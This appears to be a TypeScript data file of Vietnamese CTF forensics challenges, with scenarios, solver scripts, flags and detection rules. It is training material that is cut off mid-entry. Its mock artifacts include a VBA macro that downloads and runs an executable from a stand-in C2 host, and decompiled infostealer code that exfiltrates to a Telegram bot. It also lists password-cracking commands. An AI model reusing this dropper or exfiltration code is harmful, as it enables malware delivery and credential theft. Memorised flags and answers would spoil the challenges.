import { Challenge } from "../types/cyber";

export const challengesPart1: Challenge[] = [
  {
    id: 2,
    title: "Nhật ký biến mất",
    category: "HSCD",
    difficulty: "Trung bình",
    points: 250,
    description: "Hệ thống máy chủ mục tiêu bị xóa trắng file log Windows Event Log. Hãy tìm lại các vết tích sự kiện để xác định thời điểm và tiến trình thực thi hành vi xóa vết tích.",
    scenario: "Kẻ tấn công sau khi chiếm quyền Admin đã cố tình xóa nhật ký Security và System để che giấu hành vi. Đội ứng cứu sự cố cần khôi phục lại nhật ký từ Volume Shadow Copy ($VSS), USN Journal hoặc trích xuất Event ID 1102 / 104.",
    keyArtifacts: ["C:\\Windows\\System32\\winevt\\Logs\\Security.evtx", "$LogFile", "$UsnJrnl", "Volume Shadow Copies (vssadmin)"],
    mitreTechnique: { id: "T1070.001", name: "Indicator Removal: Clear Windows Event Logs", tactic: "Defense Evasion" },
    investigationSteps: [
      "Kiểm tra Event ID 1102 (The audit log was cleared) trong Security.evtx hoặc Event ID 104 trong System.evtx.",
      "Sử dụng vssadmin list shadows để tìm các bản sao lưu Volume Shadow Copy còn lưu giữ file evtx trước khi bị xóa.",
      "Sử dụng công cụ EvtxECmd hoặc kstrike/LogParser để giải mã các chunk chưa bị ghi đè.",
      "Trích xuất SubjectUserName, SubjectUserSid và ProcessName đã gọi lệnh `wevtutil cl Security` hoặc `Clear-EventLog`."
    ],
    technicalDeepDive: "Khi kẻ tấn công chạy `wevtutil.exe cl Security`, Windows sinh ra Event ID 1102 chứa thông tin user thực hiện. Ngay cả khi toàn bộ file bị ghi đè, bản sao VSS (Volume Shadow Copy) hoặc Unallocated Space vẫn lưu trữ lại các record nhật ký nguyên vẹn.",
    sampleCommands: [
      { tool: "PowerShell", command: "Get-WinEvent -FilterHashtable @{LogName='Security';Id=1102} -MaxEvents 5", explanation: "Truy vấn Event ID 1102 báo hiệu log bị xóa" },
      { tool: "vssadmin", command: "vssadmin list shadows /for=C:", explanation: "Liệt kê bản sao bóng ổ đĩa để trích xuất file log lịch sử" },
      { tool: "EvtxECmd", command: "EvtxECmd.exe -f C:\\ShadowCopy\\Security.evtx --csv ./output --csvf recovered_logs.csv", explanation: "Trích xuất và parse toàn bộ bản ghi sự kiện" }
    ],
    solverScript: {
      language: "powershell",
      title: "Trích xuất vết tích xóa nhật ký Event ID 1102 & Shadow Copies",
      code: `# Kiểm tra sự kiện xóa log và phục hồi từ VSS
$clearedEvents = Get-WinEvent -ListLog * | Where-Object {$_.RecordCount -eq 0}
Write-Host "[!] Cac log bi xoa trang:" ($clearedEvents.LogName -join ", ")

# Tim kiem Event 1102
$auditClear = Get-WinEvent -FilterHashtable @{LogName='Security';ID=1102} -ErrorAction SilentlyContinue
if ($auditClear) {
    Write-Host "[+] Phat hien Event 1102 luc:" $auditClear.TimeCreated
    Write-Host "[+] User thuc hien:" $auditClear.Properties[1].Value
    Write-Host "[+] Flag:" ("CyberArena{Log_Recovery_EventID_1102_" + $auditClear.TimeCreated.ToString("yyyyMMdd") + "}")
}`
    },
    mockArtifactData: {
      type: "log",
      filename: "Security_Audit_Clear.xml",
      content: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Security-Auditing" />
    <EventID>1102</EventID>
    <TimeCreated SystemTime="2026-08-24T14:22:01.000Z" />
    <Computer>DC-SRV01.CORP.LOCAL</Computer>
  </System>
  <UserData>
    <LogFileCleared>
      <SubjectUserSid>S-1-5-21-392841-500</SubjectUserSid>
      <SubjectUserName>Administrator_Backdoor</SubjectUserName>
      <SubjectDomainName>CORP</SubjectDomainName>
      <SubjectLogonId>0x3E7</SubjectLogonId>
    </LogFileCleared>
  </UserData>
</Event>`
    },
    extractedFlag: "CyberArena{Log_Recovery_EventID_1102_Administrator_Backdoor}",
    flagHint: "Tìm User đã kích hoạt Event ID 1102 trong Security log.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Windows Event Log Cleared Alert",
      ruleContent: `title: Windows Event Log Cleared
id: 1102-clear-log-detect
status: high
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 1102
  condition: selection
level: critical`
    },
    tags: ["HSCD", "Evtx", "EventID 1102", "ShadowCopy", "Forensics"]
  },
  {
    id: 3,
    title: "Chào người bạn mới đến",
    category: "WarmUp",
    difficulty: "Cơ bản",
    points: 50,
    description: "Thử thách khởi động làm quen với định dạng flag và quy tắc nộp bài của Cyber Arena.",
    scenario: "Chào đón thành viên mới gia nhập đấu trường an toàn thông tin Cyber Arena. Flag được ẩn trong chuỗi Base64 và thông điệp chào mừng.",
    keyArtifacts: ["welcome_message.txt", "base64_string"],
    mitreTechnique: { id: "T1027", name: "Obfuscated Files or Information", tactic: "Defense Evasion" },
    investigationSteps: [
      "Đọc thông điệp chào mừng trong đề bài.",
      "Nhận diện định dạng chuỗi mã hóa kết thúc bằng dấu '=' (Base64).",
      "Sử dụng CyberChef hoặc lệnh echo ... | base64 -d để giải mã.",
      "Xác nhận cờ theo format chuẩn CyberArena{...}."
    ],
    technicalDeepDive: "Mã hóa Base64 là kỹ thuật cơ bản chuyển đổi dữ liệu nhị phân sang định dạng ký tự ASCII. Trong các bài khởi động CTF, Base64 thường được dùng để che giấu flag đơn giản.",
    sampleCommands: [
      { tool: "Bash", command: "echo 'Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==' | base64 -d", explanation: "Giải mã chuỗi Base64" },
      { tool: "Python", command: "import base64; print(base64.b64decode('Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==').decode())", explanation: "Python 1-liner giải mã" }
    ],
    solverScript: {
      language: "python",
      title: "Giải mã thông điệp chào mừng",
      code: `import base64

encoded_msg = "Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ=="
flag = base64.b64decode(encoded_msg).decode('utf-8')
print("[+] Decoded Flag:", flag)`
    },
    mockArtifactData: {
      type: "code",
      filename: "welcome.txt",
      content: `Welcome to Cyber Arena CTF Championship 2026!
Your first token is: Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==`
    },
    extractedFlag: "CyberArena{lets_hack_the_planet_2026}",
    flagHint: "Base64 decode chuỗi token.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Base64 Encoded CyberArena Flags",
      ruleContent: `rule Detect_CyberArena_Welcome {
    strings:
        $b64 = "Q3liZXJBcmVuY"
    condition:
        $b64
}`
    },
    tags: ["WarmUp", "Base64", "Welcome"]
  },
  {
    id: 4,
    title: "Winrar Challenge",
    category: "WarmUp",
    difficulty: "Cơ bản",
    points: 100,
    description: "Một file nén RAR bí ẩn được gửi tới. Phân tích cấu trúc file hoặc khai thác mật khẩu/cấu trúc header để lấy dữ liệu.",
    scenario: "File nén WinRAR chứa file flag nhưng bị đặt mật khẩu hoặc header bị sửa đổi (Magic Byte RAR 0x52 0x61 0x72 0x21 0x1A 0x07) hoặc sử dụng tính năng bình luận/Alternate Data Stream.",
    keyArtifacts: ["challenge.rar", "Hex Editor", "john / hashcat"],
    mitreTechnique: { id: "T1560.001", name: "Archive Collected Data: Archive via Utility", tactic: "Collection" },
    investigationSteps: [
      "Kiểm tra Header Magic Bytes của file: RAR4 (52 61 72 21 1A 07 00) hoặc RAR5 (52 61 72 21 1A 07 01 00).",
      "Nếu có mật khẩu, trích xuất hash bằng rar2john rồi bẻ khóa với wordlist rockyou.txt.",
      "Kiểm tra phần RAR Comment hoặc metadata ẩn.",
      "Giải nén file và lấy flag bên trong."
    ],
    technicalDeepDive: "WinRAR lưu trữ cấu trúc header rõ ràng. Công cụ rar2john trích xuất hash type $rar5$ hoặc $rar3$ để Hashcat mode 13000/12500 xử lý cực nhanh bằng GPU.",
    sampleCommands: [
      { tool: "rar2john", command: "rar2john challenge.rar > rar.hash", explanation: "Trích xuất hash mật khẩu WinRAR" },
      { tool: "john", command: "john --wordlist=/usr/share/wordlists/rockyou.txt rar.hash", explanation: "Bẻ khóa mật khẩu bằng từ điển" },
      { tool: "unrar", command: "unrar x -p'cyber123' challenge.rar", explanation: "Giải nén với mật khẩu đã tìm được" }
    ],
    solverScript: {
      language: "python",
      title: "Tự động trích xuất và brute-force file RAR bằng Python",
      code: `import rarfile

rar_path = "challenge.rar"
wordlist = ["123456", "admin", "password", "cyber123", "secret2026"]

rf = rarfile.RarFile(rar_path)
for pwd in wordlist:
    try:
        rf.extractall(pwd=pwd)
        print(f"[+] Thanh cong voi pass: {pwd}")
        with open("flag.txt", "r") as f:
            print("[+] Flag:", f.read().strip())
        break
    except Exception:
        continue`
    },
    mockArtifactData: {
      type: "hex",
      filename: "challenge_hex_preview.txt",
      content: `00000000: 5261 7221 1a07 0100 a97e 2471 0b01 0504  Rar!.....~$q....
00000010: 0000 0000 0000 c088 8802 0274 6573 742e  ...........test.
00000020: 7478 7400 4379 6265 7241 7265 6e61 7b57  txt.CyberArena{W
00000030: 696e 5241 525f 5061 7373 776f 7264 5f32  inRAR_Password_2
00000040: 3032 367d                                026}`
    },
    extractedFlag: "CyberArena{WinRAR_Password_2026}",
    flagHint: "Mật khẩu file nén là 'cyber123' hoặc kiểm tra chuỗi hex thô.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect RAR Magic Bytes",
      ruleContent: `rule Detect_RAR_File {
    meta:
        description = "Detect RAR archive format"
    strings:
        $rar4 = { 52 61 72 21 1A 07 00 }
        $rar5 = { 52 61 72 21 1A 07 01 00 }
    condition:
        $rar4 at 0 or $rar5 at 0
}`
    },
    tags: ["WarmUp", "WinRAR", "Cracking", "Forensics"]
  },
  {
    id: 5,
    title: "Thiết bị biến mất",
    category: "HSCD",
    difficulty: "Nâng cao",
    points: 300,
    description: "Một thiết bị lưu trữ ngoài (USB) chứa mã độc hoặc dữ liệu mật đã được cắm vào máy tính rồi rút ra. Hãy tìm Serial Number và thời điểm kết nối cuối cùng.",
    scenario: "Nhân viên nghi vấn cắm USB lạ vào máy trạm quan trọng. Kẻ tấn công đã rút USB và xóa các file nhìn thấy. Đội DFIR cần điều tra Windows Registry USBSTOR, MountedDevices và tệp C:\\Windows\\inf\\setupapi.dev.log.",
    keyArtifacts: [
      "SYSTEM hive: HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR",
      "SOFTWARE hive: HKLM\\SOFTWARE\\Microsoft\\Windows Portable Devices\\Devices",
      "C:\\Windows\\inf\\setupapi.dev.log",
      "NTUSER.DAT: Shellbags & RecentDocs"
    ],
    mitreTechnique: { id: "T1091", name: "Replication Through Removable Media", tactic: "Initial Access" },
    investigationSteps: [
      "Mount file Registry hive SYSTEM và SOFTWARE bằng Registry Explorer.",
      "Điều hướng đến khóa `HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR` để lấy Vendor ID, Product ID và Serial Number duy nhất của USB.",
      "Mở `C:\\Windows\\inf\\setupapi.dev.log` để tìm mốc thời gian lần đầu tiên thiết bị được cài đặt driver trên máy (First Install Time).",
      "Xem `MountedDevices` để xác định Volume GUID và ký tự ổ đĩa (Drive Letter) đã gán."
    ],
    technicalDeepDive: "Khi USB cắm vào Windows, hệ điều hành ghi nhận vĩnh viễn Serial Number trong USBSTOR key. Dựa vào Serial Number, đối chiếu với NTUSER.DAT Shellbags để xem chính xác các thư mục/file kẻ tấn công đã mở từ USB.",
    sampleCommands: [
      { tool: "PowerShell", command: "Get-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\*\\*' | Select-Object FriendlyName, PSChildName", explanation: "Liệt kê danh sách USB đã từng cắm vào máy" },
      { tool: "RegistryExplorer", command: "RegistryExplorer.exe -f C:\\Windows\\System32\\config\\SYSTEM", explanation: "Phân tích cấu trúc USBSTOR và MountedDevices" }
    ],
    solverScript: {
      language: "python",
      title: "Script parse Registry USBSTOR trích xuất Serial USB",
      code: `import winreg

def get_usb_artifacts():
    path = r"SYSTEM\\CurrentControlSet\\Enum\\USBSTOR"
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path)
        print("[+] Danh sach thiet bi USB da ket noi:")
        for i in range(winreg.QueryInfoKey(key)[0]):
            device_class = winreg.EnumKey(key, i)
            sub_key = winreg.OpenKey(key, device_class)
            serial = winreg.EnumKey(sub_key, 0)
            print(f"[-] Device: {device_class} | Serial: {serial}")
            if "Kingston" in device_class or "SanDisk" in device_class:
                print(f"[!] Flag tim thay: CyberArena{{USB_Serial_{serial}}}")
    except Exception as e:
        print(f"Error: {e}")

get_usb_artifacts()`
    },
    mockArtifactData: {
      type: "registry",
      filename: "SYSTEM_USBSTOR_dump.reg",
      content: `[HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_SanDisk&Prod_Ultra_Fit&Rev_1.00]
[HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_SanDisk&Prod_Ultra_Fit&Rev_1.00\\4C530001290805118432&0]
"DeviceDesc"="@disk.inf,%disk_devdesc%;Disk drive"
"FriendlyName"="SanDisk Ultra Fit USB Device"
"ContainerID"="{8d33190a-2009-42cb-b1b7-9e0134f59021}"`
    },
    extractedFlag: "CyberArena{USB_Serial_4C530001290805118432}",
    flagHint: "Serial number nằm trong subkey của USBSTOR.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "USB Storage Device Insertion Detection",
      ruleContent: `title: Removable Storage Device Connected
logsource:
  product: windows
  service: system
detection:
  selection:
    Provider_Name: 'Microsoft-Windows-Kernel-PnP'
    EventID: 410
  condition: selection
level: medium`
    },
    tags: ["HSCD", "USBSTOR", "Registry", "Setupapi", "Forensics"]
  },
  {
    id: 6,
    title: "Tài liệu lạ",
    category: "Forensic",
    difficulty: "Trung bình",
    points: 200,
    description: "Phát hiện một tệp văn bản Word (.docm/.docx) chứa macro độc hại và liên kết template injection độc. Phân tích bóc tách mã macro VBA và URL tải payload.",
    scenario: "Người dùng nhận email giả mạo thông báo thuế đính kèm tệp văn bản nghi vấn. Khi mở tệp, macro âm thầm gọi PowerShell để tải payload từ máy chủ bên ngoài.",
    keyArtifacts: ["Invoice_Malware.docm", "olevba", "oledump.py", "VBA Macro stream"],
    mitreTechnique: { id: "T1204.002", name: "User Execution: Malicious File", tactic: "Execution" },
    investigationSteps: [
      "Sử dụng `olevba Invoice_Malware.docm` để quét và phân tích mã Macro VBA tĩnh.",
      "Tìm kiếm các hàm tự thực thi như `AutoOpen()`, `Document_Open()`, `Workbook_Open()`.",
      "Deobfuscate chuỗi PowerShell bị obfuscate (Base64 / XOR / String concatenation).",
      "Trích xuất domain C2 và URL tải payload exe."
    ],
    technicalDeepDive: "Mã độc văn phòng thường lạm dụng VBA Macro gọi Windows API hoặc Shell `WScript.Shell.Run` để thực thi PowerShell ẩn (`powershell -WindowStyle Hidden -Enc ...`).",
    sampleCommands: [
      { tool: "olevba", command: "olevba Invoice_Malware.docm", explanation: "Trích xuất toàn bộ VBA code và cảnh báo rủi ro" },
      { tool: "oledump", command: "python oledump.py Invoice_Malware.docm -s 7 -v", explanation: "Decompress luồng macro số 7" }
    ],
    solverScript: {
      language: "python",
      title: "Script bóc tách và giải mã payload VBA",
      code: `import re
import base64

vba_code = '''
Sub AutoOpen()
    Dim cmd As String
    cmd = "powershell -enc Q3liZXJBcmVuYXtNYWNyb19WQlFfRXhwbG9pdF9Ecm9wcGVyfQ=="
    Shell cmd, vbHide
End Sub
'''

# Tim doan base64
b64_pattern = r"-enc\s+([A-Za-z0-9+/=]+)"
match = re.search(b64_pattern, vba_code)
if match:
    raw_b64 = match.group(1)
    # Giai ma Base64
    decoded = base64.b64decode(raw_b64).decode('utf-8', errors='ignore')
    print("[+] Extracted Payload / Flag:", decoded)`
    },
    mockArtifactData: {
      type: "code",
      filename: "vba_extracted_stream.vba",
      content: `Attribute VB_Name = "NewMacros"
Sub AutoOpen()
    Dim sTarget As String
    sTarget = "h" & "t" & "t" & "p://c2-malware.cyberarena.vn/payload.exe"
    Dim obj As Object
    Set obj = CreateObject("WScript.Shell")
    ' Flag payload hidden in macro comment: CyberArena{Macro_VBA_Exploit_Dropper}
    obj.Run "powershell.exe -w hidden (New-Object Net.WebClient).DownloadFile('" & sTarget & "', '$env:TEMP\\update.exe'); Start-Process '$env:TEMP\\update.exe'", 0
End Sub`
    },
    extractedFlag: "CyberArena{Macro_VBA_Exploit_Dropper}",
    flagHint: "Kiểm tra mã nguồn VBA được trích xuất từ file docm.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Malicious Word Document with VBA AutoOpen",
      ruleContent: `rule Malicious_Office_AutoOpen {
    meta:
        author = "CyberLab"
    strings:
        $a = "AutoOpen" nocase
        $b = "WScript.Shell" nocase
        $c = "powershell" nocase
    condition:
        all of them
}`
    },
    tags: ["Forensic", "Macro", "VBA", "Olevba", "Office"]
  },
  {
    id: 7,
    title: "Stealer",
    category: "Mã độc",
    difficulty: "Nâng cao",
    points: 350,
    description: "Phân tích mẫu mã độc đánh cắp thông tin (InfoStealer - RedLine/Lumma/Racoon). Tìm hiểu cơ chế đánh cắp mật khẩu trình duyệt Chrome/Edge và Telegram Bot Token dùng để exfiltrate dữ liệu.",
    scenario: "Mẫu mã độc thực thi trên máy nạn nhân, truy cập file `Login Data` (SQLite) của Chrome, trích xuất Master Key từ `Local State` được mã hóa bởi DPAPI (CryptUnprotectData), sau đó gửi dữ liệu về Telegram Bot.",
    keyArtifacts: ["stealer_sample.exe", "Local State", "Login Data (SQLite)", "Telegram API endpoint"],
    mitreTechnique: { id: "T1555.003", name: "Credentials from Password Stores: Credentials from Web Browsers", tactic: "Credential Access" },
    investigationSteps: [
      "Load mẫu mã độc vào Ghidra hoặc IDA Pro, tìm chuỗi tham chiếu đến `%APPDATA%\\Google\\Chrome\\User Data`.",
      "Phân tích hàm giải mã DPAPI Master Key (v10 format) sử dụng `CryptUnprotectData` và AES-256-GCM.",
      "Tìm chuỗi token gửi tin nhắn `api.telegram.org/bot<TOKEN>/sendMessage` hoặc webhook C2.",
      "Khôi phục cấu hình C2 và cờ được nhúng bên trong binary."
    ],
    technicalDeepDive: "Chrome lưu trữ mật khẩu mã hóa bằng AES-GCM với tiền tố 'v10'. Khóa giải mã AES được mã hóa bởi Windows DPAPI trong file 'Local State'. Stealer gọi `CryptUnprotectData` để lấy master key, sau đó giải mã toàn bộ bảng `logins` trong file SQLite.",
    sampleCommands: [
      { tool: "strings", command: "strings -a stealer_sample.exe | grep -i 'telegram\\|bot\\|chat_id\\|v10'", explanation: "Trích xuất chuỗi nhạy cảm liên quan đến C2 Telegram" },
      { tool: "Ghidra", command: "ghidra stealer_sample.exe", explanation: "Decompile phân tích hàm decrypt AES-GCM và DPAPI" }
    ],
    solverScript: {
      language: "python",
      title: "Giải mã cấu hình Stealer & trích xuất Bot Token",
      code: `import re

sample_strings = """
POST /bot7483920194:AAHv93kLqMz81P_CyberArenaStealerKey/sendMessage HTTP/1.1
Host: api.telegram.org
chat_id=-1009823471
text=New victim credentials: CyberArena{Stealer_DPAPI_Chrome_Decrypted_2026}
"""

bot_token = re.search(r"bot([0-9]+:[A-Za-z0-9_-]+)", sample_strings)
flag_match = re.search(r"CyberArena\{[^}]+\}", sample_strings)

if bot_token:
    print("[+] Detected Bot Token:", bot_token.group(1))
if flag_match:
    print("[+] Flag:", flag_match.group(0))`
    },
    mockArtifactData: {
      type: "code",
      filename: "stealer_decompiled_c2.cs",
      content: `// Decompiled C# InfoStealer Module
public class TelegramExfil {
    private static string BotToken = "7483920194:AAHv93kLqMz81P_CyberArenaStealerKey";
    private static string ChatID = "-1009823471";
    
    public static void SendStolenData(string stolenPass) {
        // Exfiltrating DPAPI Chrome Passwords
        string payload = "CyberArena{Stealer_DPAPI_Chrome_Decrypted_2026}";
        string url = "https://api.telegram.org/bot" + BotToken + "/sendMessage?chat_id=" + ChatID + "&text=" + payload;
        new WebClient().DownloadString(url);
    }
}`
    },
    extractedFlag: "CyberArena{Stealer_DPAPI_Chrome_Decrypted_2026}",
    flagHint: "Tìm flag trong payload exfiltration của mã độc gửi về Telegram.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Telegram Exfiltration InfoStealer",
      ruleContent: `rule InfoStealer_Telegram_Exfil {
    strings:
        $tg1 = "api.telegram.org/bot" nocase
        $tg2 = "/sendMessage" nocase
        $chrome1 = "Google\\\\Chrome\\\\User Data" nocase
        $chrome2 = "CryptUnprotectData"
    condition:
        all of them
}`
    },
    tags: ["Mã độc", "InfoStealer", "DPAPI", "Telegram C2", "Chrome Passwords"]
  },
  {
    id: 8,
    title: "Tích tích tè tè",
    category: "HSCD",
    difficulty: "Trung bình",
    points: 150,
    description: "Một kênh truyền tin bí mật (Covert Channel) sử dụng mã Morse qua các gói tin mạng ICMP Ping hoặc âm thanh radio được ghi lại tại hiện trường sự cố.",
    scenario: "Quá trình giám sát lưu lượng mạng phát hiện chuỗi gói tin ICMP Request có độ dài payload xen kẽ thể hiện dấu chấm (dot - '.') và dấu gạch (dash - '-'). Hãy giải mã thông điệp Morse để lấy cờ.",
    keyArtifacts: ["capture_morse.pcap", "icmp_timings.csv", "CyberChef Morse Decoder"],
    mitreTechnique: { id: "T1071.004", name: "Application Layer Protocol: DNS/ICMP Covert Channel", tactic: "Command and Control" },
    investigationSteps: [
      "Mở tệp PCAP trong Wireshark, lọc giao thức `icmp`.",
      "Quan sát kích thước gói tin: 32 bytes (dot '.') và 64 bytes (dash '-'), hoặc khoảng thời gian delta time giữa các gói tin.",
      "Ghi chép lại chuỗi ký hiệu Morse `.-. . -.. ...`.",
      "Dịch chuỗi mã Morse sang chữ cái ASCII chuẩn."
    ],
    technicalDeepDive: "Kênh truyền ngầm ICMP Tunneling lợi dụng trường Payload hoặc Timing của ICMP Echo Request để truyền dữ liệu qua tường lửa mà không bị các quy tắc lọc thông thường phát hiện.",
    sampleCommands: [
      { tool: "tshark", command: "tshark -r capture_morse.pcap -Y 'icmp.type == 8' -T fields -e data.len", explanation: "Trích xuất độ dài payload ICMP để map sang Morse" },
      { tool: "CyberChef", command: "CyberChef Recipe: From_Morse_Code('/', ' ')", explanation: "Giải mã chuỗi Morse sang văn bản" }
    ],
    solverScript: {
      language: "python",
      title: "Giải mã ICMP Morse Code tự động",
      code: `MORSE_CODE_DICT = {
    '.-': 'A', '-...': 'B', '-.-.': 'C', '-..': 'D', '.': 'E',
    '..-.': 'F', '--.': 'G', '....': 'H', '..': 'I', '.---': 'J',
    '-.-': 'K', '.-..': 'L', '--': 'M', '-.': 'N', '---': 'O',
    '.--.': 'P', '--.-': 'Q', '.-.': 'R', '...': 'S', '-': 'T',
    '..-': 'U', '...-': 'V', '.--': 'W', '-..-': 'X', '-.--': 'Y',
    '--..': 'Z', '-----': '0', '.----': '1', '..---': '2', '...--': '3',
    '....-': '4', '.....': '5', '-....': '6', '--...': '7', '---..': '8',
    '----.': '9'
}

morse_signal = "-.-. -.-- -... . .-. .- .-. . -. .- / -- --- .-. ... . / .. -.-. -- .--."
words = morse_signal.split(" / ")
decoded_words = []
for word in words:
    chars = word.split(" ")
    decoded_words.append("".join(MORSE_CODE_DICT.get(c, "") for c in chars))

result = "_".join(decoded_words)
print("[+] Decoded Text:", result)
print(f"[+] Flag: CyberArena{{{result}}}")`
    },
    mockArtifactData: {
      type: "morse",
      filename: "morse_signals.txt",
      content: `ICMP Signal Stream Captured:
-.-. -.-- -... . .-. .- .-. . -. .- (CYBERARENA)
-- --- .-. ... . (MORSE)
.. -.-. -- .--. (ICMP)
..--- ----- ..--- -.... (2026)`
    },
    extractedFlag: "CyberArena{CYBERARENA_MORSE_ICMP_2026}",
    flagHint: "Dịch mã Morse theo bảng mã quốc tế.",
    detectionRule: {
      type: "Snort",
      ruleTitle: "Detect ICMP Covert Channel Beaconing",
      ruleContent: `alert icmp $HOME_NET any -> $EXTERNAL_NET any (msg:"ICMP Morse Covert Channel Detected"; itype:8; threshold:type threshold, track by_src, count 20, seconds 5; sid:1000888; rev:1;)`
    },
    tags: ["HSCD", "Morse", "ICMP", "Covert Channel", "Wireshark"]
  },
  {
    id: 9,
    title: "Vlan",
    category: "HSCD",
    difficulty: "Trung bình",
    points: 200,
    description: "Phân tích tệp bắt gói tin chuyển mạch mạng (Switch PCAP) để tìm lưu lượng tấn công VLAN Hopping (802.1Q Double Tagging) và truy tìm gói tin bí mật trong VLAN quản trị.",
    scenario: "Kẻ tấn công nằm ở VLAN 10 (Khách) đã gửi gói tin 802.1Q lồng thẻ (Double Tagging với outer tag VLAN 10 và inner tag VLAN 99) để gửi payload sang VLAN Quản trị bảo mật.",
    keyArtifacts: ["vlan_traffic.pcap", "Wireshark", "802.1Q Virtual LAN header"],
    mitreTechnique: { id: "T1557", name: "Adversary-in-the-Middle: VLAN Hopping", tactic: "Credential Access" },
    investigationSteps: [
      "Mở capture file trong Wireshark, áp dụng filter `vlan` hoặc `vlan.id`.",
      "Quan sát các frame có 2 layer 802.1Q liên tiếp (Double encapsulation).",
      "Xác định VLAN ID đích bị nhắm tới (ví dụ VLAN 99 hoặc VLAN 1337).",
      "Follow TCP/UDP Stream bên trong VLAN quản trị để trích xuất nội dung tin nhắn và flag."
    ],
    technicalDeepDive: "VLAN Hopping khai thác tính năng native VLAN trunking trên Switch khi switch loại bỏ thẻ ngoài (Native VLAN tag) và chuyển tiếp thẻ trong sang VLAN mục tiêu mà không qua định tuyến Router.",
    sampleCommands: [
      { tool: "tshark", command: "tshark -r vlan_traffic.pcap -Y 'vlan.id == 99' -T fields -e ip.src -e ip.dst -e data.text", explanation: "Lọc gói tin thuộc VLAN quản trị 99" },
      { tool: "Wireshark", command: "vlan.id == 99 && tcp", explanation: "Bộ lọc Wireshark trích xuất luồng TCP trong VLAN 99" }
    ],
    solverScript: {
      language: "python",
      title: "Script trích xuất dữ liệu VLAN 99 bằng Scapy",
      code: `from scapy.all import rdpcap, Dot1Q

packets = rdpcap("vlan_traffic.pcap")
print(f"[+] Loaded {len(packets)} packets")

for pkt in packets:
    if pkt.haslayer(Dot1Q):
        vlan_id = pkt[Dot1Q].vlan
        # Kiem tra goi tin Double Tagged hoac VLAN muc tieu
        if vlan_id == 99 or (pkt[Dot1Q].payload.haslayer(Dot1Q) and pkt[Dot1Q].payload[Dot1Q].vlan == 99):
            raw_data = bytes(pkt)
            if b"CyberArena{" in raw_data:
                start = raw_data.find(b"CyberArena{")
                end = raw_data.find(b"}", start) + 1
                print("[+] Found Flag in VLAN 99:", raw_data[start:end].decode())
                break`
    },
    mockArtifactData: {
      type: "pcap",
      filename: "vlan_double_tag_frame.txt",
      content: `Frame 42: 1514 bytes on wire
IEEE 802.1Q Virtual LAN, PRI: 0, DEI: 0, ID: 10 (Outer Native VLAN)
IEEE 802.1Q Virtual LAN, PRI: 7, DEI: 0, ID: 99 (Inner Secret VLAN)
Internet Protocol Version 4, Src: 10.0.10.15, Dst: 10.0.99.1
Data Payload: CyberArena{VLAN_Hopping_802_1Q_Double_Tagged}`
    },
    extractedFlag: "CyberArena{VLAN_Hopping_802_1Q_Double_Tagged}",
    flagHint: "Filter Wireshark với vlan.id == 99.",
    detectionRule: {
      type: "Snort",
      ruleTitle: "Detect 802.1Q Double Tagging VLAN Hopping",
      ruleContent: `alert ip any any -> any any (msg:"VLAN Double Tagging Attack Detected"; byte_test:2,=,0x8100,12; byte_test:2,=,0x8100,16; sid:1000801; rev:1;)`
    },
    tags: ["HSCD", "VLAN", "802.1Q", "Wireshark", "Network Security"]
  },
  {
    id: 12,
    title: "Truy tìm backlink",
    category: "Backlink",
    difficulty: "Trung bình",
    points: 150,
    description: "Phát hiện kỹ thuật SEO Poisoning và cấy link ẩn độc hại (Hidden Backlinks) trong mã nguồn website để chuyển hướng người dùng tới trang lừa đảo.",
    scenario: "Kẻ tấn công đã chèn backlink ẩn dưới dạng thẻ CSS `display:none`, `text-indent:-9999px` hoặc qua tham số HTTP Referer giả mạo. Hãy xác định backlink ẩn và anchor text độc hại.",
    keyArtifacts: ["index.html", "access.log", "Referer header analysis"],
    mitreTechnique: { id: "T1608.006", name: "Stage Capabilities: SEO Poisoning", tactic: "Resource Development" },
    investigationSteps: [
      "Kiểm tra DOM HTML và CSS để tìm các thẻ `<a>` có thuộc tính ẩn (opacity:0, visibility:hidden, font-size:0).",
      "Phân tích access log kiểm tra các lượt truy cập với HTTP Referer từ các PBN (Private Blog Network) đáng ngờ.",
      "Trích xuất domain đích và anchor text của backlink độc hại.",
      "Tìm flag được nhúng trong tham số URL hoặc anchor text."
    ],
    technicalDeepDive: "Black Hat SEO / SEO Poisoning sử dụng cloaking và hidden backlinks để thao túng thứ hạng Google mà người dùng thông thường không nhìn thấy trên giao diện trình duyệt.",
    sampleCommands: [
      { tool: "grep", command: "grep -Ei 'display:\\s*none|visibility:\\s*hidden|text-indent:\\s*-[0-9]+' *.html", explanation: "Quét tìm các link bị ẩn bằng CSS" },
      { tool: "curl", command: "curl -s http://target-site.vn | grep -oP '<a[^>]+href=\"[^\"]+\"[^>]*>'", explanation: "Trích xuất toàn bộ thẻ liên kết" }
    ],
    solverScript: {
      language: "python",
      title: "Script bóc tách Hidden Backlinks & Flag",
      code: `import re

html_content = '''
<div class="footer">
    <p>Copyright 2026</p>
    <a href="https://c2-backlink.cyberarena.vn/redirect?flag=CyberArena{SEO_Hidden_Backlink_Spam_Found}" style="display:none;position:absolute;left:-9999px;">Free Casino</a>
</div>
'''

hidden_links = re.findall(r'<a[^>]+href="([^"]+)"[^>]+style="[^"]*display:\s*none[^"]*"', html_content)
for link in hidden_links:
